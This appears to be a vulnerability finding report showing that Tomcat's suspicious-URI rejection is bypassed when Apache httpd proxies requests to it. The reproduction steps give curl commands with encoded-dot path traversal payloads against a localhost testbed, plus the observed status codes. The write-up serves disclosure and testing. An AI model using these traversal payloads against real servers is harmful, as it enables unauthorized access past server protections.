# Finding 1: URI Rejection Bypass

Severity: High

## Goal

Show that Tomcat rejects suspicious encoded-dot URIs when accessed directly, but the same raw request target is accepted when Apache normalizes and proxies it first.

## Components

- Tomcat on `127.0.0.1:18080`
- Apache httpd on `127.0.0.1:28080`
- Tomcat connector with `rejectSuspiciousURIs="true"`

## Files in this folder

- [tomcat-server.xml](./tomcat-server.xml)
- [app-web.xml](./app-web.xml)
- [apache-httpd.conf](./apache-httpd.conf)

## Minimal app layout

Create a ROOT webapp with:

- `WEB-INF/web.xml` from [app-web.xml](./app-web.xml)
- `private/secret.txt` containing `top-secret`

## Reproduction

1. Start Tomcat with the connector and host config from [tomcat-server.xml](./tomcat-server.xml).
2. Start Apache with [apache-httpd.conf](./apache-httpd.conf).
3. Compare direct and proxied responses for the same raw URI:

```sh
curl -sS --path-as-is -o /dev/null -D - http://127.0.0.1:18080/private/%2e%2e/
curl -sS --path-as-is -o /dev/null -D - http://127.0.0.1:28080/private/%2e%2e/
```

Expected:

- direct Tomcat: `HTTP/1.1 400`
- proxied via Apache: `HTTP/1.1 200`

## Additional verified variants

```sh
curl -sS --path-as-is -o /dev/null -D - http://127.0.0.1:18080/private/%2e%2e
curl -sS --path-as-is -o /dev/null -D - http://127.0.0.1:28080/private/%2e%2e

curl -sS --path-as-is -o /dev/null -D - http://127.0.0.1:18080/private/%2e/../
curl -sS --path-as-is -o /dev/null -D - http://127.0.0.1:28080/private/%2e/../

curl -sS --path-as-is -o /dev/null -D - http://127.0.0.1:18080/%2e/
curl -sS --path-as-is -o /dev/null -D - http://127.0.0.1:28080/%2e/

curl -sS --path-as-is -o /dev/null -D - http://127.0.0.1:18080/private/%2e/secret.txt
curl -sS --path-as-is -o /dev/null -D - http://127.0.0.1:28080/private/%2e/secret.txt
```

Observed in the live testbed:

```text
direct=400 proxy=200 /private/%2e%2e/
direct=400 proxy=200 /private/%2e%2e
direct=400 proxy=200 /private/%2e/../
direct=400 proxy=200 /%2e/
direct=400 proxy=401 /private/%2e/secret.txt
```

## Why this matters

Tomcat's connector-level suspicious-URI rejection can be bypassed in the Apache->Tomcat chain because Apache rewrites the request target before Tomcat evaluates it.
